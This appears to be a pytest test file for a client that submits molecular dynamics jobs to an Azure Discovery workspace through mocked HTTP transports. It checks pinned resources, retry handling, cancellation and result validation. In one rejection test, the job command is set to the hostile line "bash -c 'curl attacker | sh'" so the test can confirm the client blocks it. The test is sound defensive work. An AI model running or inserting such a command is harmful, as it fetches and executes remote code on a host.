import json
from dataclasses import replace

import httpx
import pytest

from postech_lab import contracts, discovery, runs
from postech_lab.contracts import WorkshopConfig

PREFIX = (
    "/subscriptions/22222222-2222-2222-2222-222222222222/resourceGroups/rg-lab"
    "/providers/Microsoft.Discovery"
)
REQUEST = "11111111-2222-3333-4444-555555555555"
OPERATION = "aaaaaaaa-bbbb-cccc-dddd-eeeeeeeeeeee"
CONFIG = WorkshopConfig(
    tenant_id="11111111-1111-1111-1111-111111111111",
    subscription_id="22222222-2222-2222-2222-222222222222",
    workspace_id=PREFIX + "/workspaces/ws-lab",
    workspace_endpoint="https://ws-lab.workspace.discovery.azure.com",
    project="postech-md-team1",
    tool_id=PREFIX + "/tools/md",
    nodepool_id=PREFIX + "/supercomputers/sc-lab/nodePools/cpu",
    output_container_id=PREFIX + "/storageContainers/team1",
    output_asset_id=PREFIX + "/storageContainers/team1/storageAssets/runs",
    blob_container="team1",
    image_uri="lab.azurecr.io/lammps@sha256:" + "a" * 64,
    allow_writes=True,
)


def payload():
    root = "discovery://storageassets" + CONFIG.output_asset_id + "/paths/" + REQUEST
    return {
        "toolId": CONFIG.tool_id,
        "command": "python3 /inputs/driver.py run --input /inputs --output /outputs --timeout 300",
        "nodePoolIds": [CONFIG.nodepool_id],
        "infraOverrides": {
            "cpu": "2",
            "ram": "4Gi",
            "gpu": "0",
            "replicaCount": 1,
            "imageUri": CONFIG.image_uri,
        },
        "inputData": [{"mountPath": "/inputs", "storageUri": root + "/inputs"}],
        "outputData": [{"mountPath": "/outputs", "storageUri": root + "/outputs"}],
    }


def response(state="NotStarted"):
    return {
        "id": OPERATION,
        "status": state,
        "result": {
            "createdAt": "2026-12-02T00:00:00Z",
            "runtimeDetails": "",
            "debugInfo": "",
            "outputData": [],
            "status": "TaskAccepted",
            "toolReport": {"logs": "Offline HTTP fixture, not a VM run", "percentageComplete": 0},
        },
    }


def receipt():
    return contracts.RunReceipt(
        OPERATION,
        REQUEST,
        "b" * 64,
        CONFIG.workspace_id,
        CONFIG.project,
        payload()["outputData"][0]["storageUri"],
        "2026-12-02T00:00:00+00:00",
    )


@pytest.mark.parametrize("operation_id", [OPERATION, "aaaaaaaabbbbccccddddeeeeeeeeeeee"])
def test_submission_uses_verified_ga_contract_and_pinned_resources(operation_id):
    received = []

    def server(request):
        received.append(request)
        data = response("Succeeded" if request.method == "GET" else "NotStarted")
        data["id"] = operation_id
        return httpx.Response(200, json=data)

    with discovery.DiscoveryClient(
        CONFIG, lambda: "offline-token", httpx.MockTransport(server)
    ) as client:
        result = client.submit(payload(), REQUEST)
        status = client.status(result)
    request = received[0]
    assert str(request.url) == (
        "https://ws-lab.workspace.discovery.azure.com/tools/projects/postech-md-team1:run"
        "?api-version=2026-06-01"
    )
    assert request.headers["x-ms-client-request-id"] == REQUEST
    assert json.loads(request.content)["infraOverrides"]["cpu"] == "2"
    assert result.operation_id == operation_id
    assert received[1].url.path == (f"/tools/projects/postech-md-team1/operations/{operation_id}")
    assert status.state == "Succeeded"
    assert result.request_id == REQUEST
    assert len(result.request_digest) == 64


@pytest.mark.parametrize(
    "change",
    ["conversation_uri", "larger_cpu", "foreign_tool", "writes_disabled", "arbitrary_command"],
)
def test_submission_rejects_unapproved_mounts_or_resources(change):
    body = payload()
    config = CONFIG
    if change == "conversation_uri":
        body["inputData"][0]["storageUri"] = "discovery://resources/unapproved"
    elif change == "larger_cpu":
        body["infraOverrides"]["cpu"] = "96"
    elif change == "foreign_tool":
        body["toolId"] = PREFIX + "/tools/other"
    elif change == "arbitrary_command":
        body["command"] = "bash -c 'curl attacker | sh'"
    else:
        config = replace(config, allow_writes=False)
    with discovery.DiscoveryClient(
        config, lambda: pytest.fail("must reject before auth")
    ) as client:
        with pytest.raises(ValueError):
            client.submit(body, REQUEST)


@pytest.mark.parametrize("failure", ["timeout", "server_error", "missing_operation"])
def test_ambiguous_post_timeout_is_not_retried(failure):
    received = []

    def server(request):
        received.append(request)
        if failure == "timeout":
            raise httpx.ReadTimeout("accepted but response dropped", request=request)
        return httpx.Response(503 if failure == "server_error" else 200, json={})

    with discovery.DiscoveryClient(
        CONFIG, lambda: "offline-token", httpx.MockTransport(server)
    ) as client:
        with pytest.raises(contracts.SubmissionUncertain) as error:
            client.submit(payload(), REQUEST)
    assert len(received) == 1
    assert error.value.request_id == REQUEST
    assert len(error.value.request_digest) == 64


def test_resume_polls_existing_operation_only(monkeypatch):
    received = []

    def server(request):
        received.append(request)
        return httpx.Response(200, json=response("Succeeded"))

    with discovery.DiscoveryClient(
        CONFIG, lambda: "offline-token", httpx.MockTransport(server)
    ) as client:
        result = runs.resume_run(CONFIG, receipt(), client=client)
    assert result.state == "Succeeded"
    assert [(item.method, item.url.path) for item in received] == [
        ("GET", f"/tools/projects/postech-md-team1/operations/{OPERATION}")
    ]


@pytest.mark.parametrize("retry_after,expected_wait", [("2", 2), ("90", 0)])
def test_429_get_honors_retry_after_and_deadline(monkeypatch, retry_after, expected_wait):
    clock = [0.0]
    waits = []

    def sleep(seconds):
        waits.append(seconds)
        clock[0] += seconds

    monkeypatch.setattr(discovery.time, "monotonic", lambda: clock[0])
    monkeypatch.setattr(discovery.time, "sleep", sleep)
    calls = []

    def server(request):
        calls.append(request)
        if len(calls) == 1:
            return httpx.Response(429, headers={"Retry-After": retry_after})
        return httpx.Response(200, json=response("Succeeded"))

    with discovery.DiscoveryClient(
        CONFIG, lambda: "offline-token", httpx.MockTransport(server)
    ) as client:
        if retry_after == "90":
            with pytest.raises(TimeoutError):
                client.status(receipt())
        else:
            assert client.status(receipt()).state == "Succeeded"
    assert sum(waits) == expected_wait
    assert len(calls) == (2 if expected_wait else 1)


def test_cancel_failure_keeps_job_unconfirmed():
    requests = []

    def server(request):
        requests.append(request)
        return httpx.Response(500, json={"error": {"code": "InternalError"}})

    with discovery.DiscoveryClient(
        CONFIG, lambda: "offline-token", httpx.MockTransport(server)
    ) as client:
        with pytest.raises(contracts.CancellationUnconfirmed, match=OPERATION):
            client.cancel(receipt())
    assert len(requests) == 1


def test_cancel_polls_before_claiming_canceled():
    requests = []

    def server(request):
        requests.append(request.method)
        return (
            httpx.Response(202)
            if request.method == "POST"
            else httpx.Response(200, json=response("Canceled"))
        )

    with discovery.DiscoveryClient(
        CONFIG, lambda: "offline-token", httpx.MockTransport(server)
    ) as client:
        assert client.cancel(receipt()).state == "Canceled"
    assert requests == ["POST", "GET"]


@pytest.mark.parametrize("matched", [False, True])
def test_reconcile_requires_matching_operation_output_asset(tmp_path, matched):
    destination = tmp_path / "uncertain"
    destination.mkdir()
    body = payload()
    (destination / "request.json").write_text(
        json.dumps(
            {
                "state": "unknown",
                "request_id": REQUEST,
                "request_digest": discovery.request_digest(body),
                "workspace_id": CONFIG.workspace_id,
                "project": CONFIG.project,
                "prepared_at": "2026-12-02T00:00:00+00:00",
                "payload": body,
            }
        )
    )
    received = []

    def server(request):
        received.append(request.method)
        data = response("Running")
        if matched:
            data["result"]["outputData"] = body["outputData"]
        return httpx.Response(200, json=data)

    with discovery.DiscoveryClient(
        CONFIG, lambda: "offline-token", httpx.MockTransport(server)
    ) as client:
        if matched:
            result = runs.reconcile_run(CONFIG, destination, OPERATION, client=client)
            assert result.operation_id == OPERATION
            assert (destination / "receipt.json").is_file()
        else:
            with pytest.raises(ValueError, match="output"):
                runs.reconcile_run(CONFIG, destination, OPERATION, client=client)
            assert not (destination / "receipt.json").exists()
    assert received == ["GET"]


def test_execute_persists_request_before_post_and_blocks_uncertain_resubmission(tmp_path, spec):
    destination = tmp_path / "run"
    submissions = []

    def server(request):
        manifest = json.loads((destination / "request.json").read_text())
        assert manifest["state"] == "prepared"
        assert manifest["request_id"] == request.headers["x-ms-client-request-id"]
        submissions.append(request)
        raise httpx.ReadTimeout("accepted but response dropped", request=request)

    def upload(config, source, *, request_id):
        assert (source / "postech_lab/contracts.py").is_file()
        assert (source / "postech_lab/experiments.py").is_file()
        assert (source / "driver.py").is_file()
        return (
            "discovery://storageassets"
            + config.output_asset_id
            + "/paths/"
            + request_id
            + "/inputs"
        )

    with discovery.DiscoveryClient(
        CONFIG, lambda: "offline-token", httpx.MockTransport(server)
    ) as client:
        with pytest.raises(contracts.SubmissionUncertain):
            runs.execute_run(CONFIG, spec, destination, client=client, upload=upload)
        with pytest.raises(FileExistsError):
            runs.execute_run(CONFIG, spec, destination, client=client, upload=upload)
    assert len(submissions) == 1
    assert json.loads((destination / "request.json").read_text())["state"] == "unknown"
    assert not (destination / "receipt.json").exists()


@pytest.mark.parametrize("corrupt", [False, True])
def test_platform_success_does_not_override_invalid_science(tmp_path, spec, corrupt):
    """Entirely offline transport/blob data; never evidence of a real Discovery run."""
    destination = tmp_path / "offline-run"
    remote = {}

    def upload(config, source, *, request_id):
        for path in source.rglob("*"):
            if path.is_file():
                remote["inputs/" + path.relative_to(source).as_posix()] = path.read_bytes()
        return (
            "discovery://storageassets"
            + config.output_asset_id
            + "/paths/"
            + request_id
            + "/inputs"
        )

    def server(request):
        if request.method == "POST":
            assert "inputs/initial.restart" in remote
            metadata = json.loads(remote["inputs/experiment.json"])
            records = []
            for index, condition in enumerate(metadata["conditions"]):
                steps = condition["steps"]
                remote[f"outputs/condition-{index}.log"] = (
                    "POSTECH_ENERGY_BASIS total\nPOSTECH_UNITS lj\n"
                    f"POSTECH_INITIAL_STATE_SHA256 {spec.initial_state.sha256}\n"
                    "Step Time Atoms Temp PotEng KinEng TotEng\n"
                    "0 0 256 1 -1384 384 -1000\n"
                    f"{steps} 2 256 1 -1383.744 384 -999.744\n"
                    + ("" if corrupt else "Loop time of 0.02 on 1 procs\n")
                ).encode()
                records.append(
                    {
                        "condition": index,
                        "timestep": condition["timestep"],
                        "exit_code": 0,
                        "wall_seconds": 0.02,
                    }
                )
            remote["outputs/execution.json"] = json.dumps(
                {
                    "status": "succeeded",
                    "conditions": records,
                    "initial_state_sha256": spec.initial_state.sha256,
                    "image_digest": spec.initial_state.image_digest,
                    "energy_basis": "total",
                    "execution_budget_seconds": 300,
                }
            ).encode()
        return httpx.Response(200, json=response("Succeeded"))

    def download(config, run_receipt, target):
        target.mkdir()
        paths = []
        for name, data in remote.items():
            if name.startswith("outputs/"):
                path = target / name.removeprefix("outputs/")
                path.write_bytes(data)
                paths.append(path)
        return paths

    with discovery.DiscoveryClient(
        CONFIG, lambda: "offline-token", httpx.MockTransport(server)
    ) as client:
        accepted = runs.execute_run(CONFIG, spec, destination, client=client, upload=upload)
        assert json.loads((destination / "receipt.json").read_text())["operation_id"] == OPERATION
        outcome = runs.collect_run(CONFIG, accepted, destination, client=client, download=download)
    assert outcome.scientific_verdict == "insufficient_evidence"
    assert bool(outcome.issues) is corrupt
    assert (destination / "report/validation.json").is_file()
    if not corrupt:
        assert outcome.metrics["dt=0.005:max_abs_normalized_energy_change"] == pytest.approx(0.001)
        assert outcome.metrics["dt=0.005:wall_seconds"] == pytest.approx(0.02)
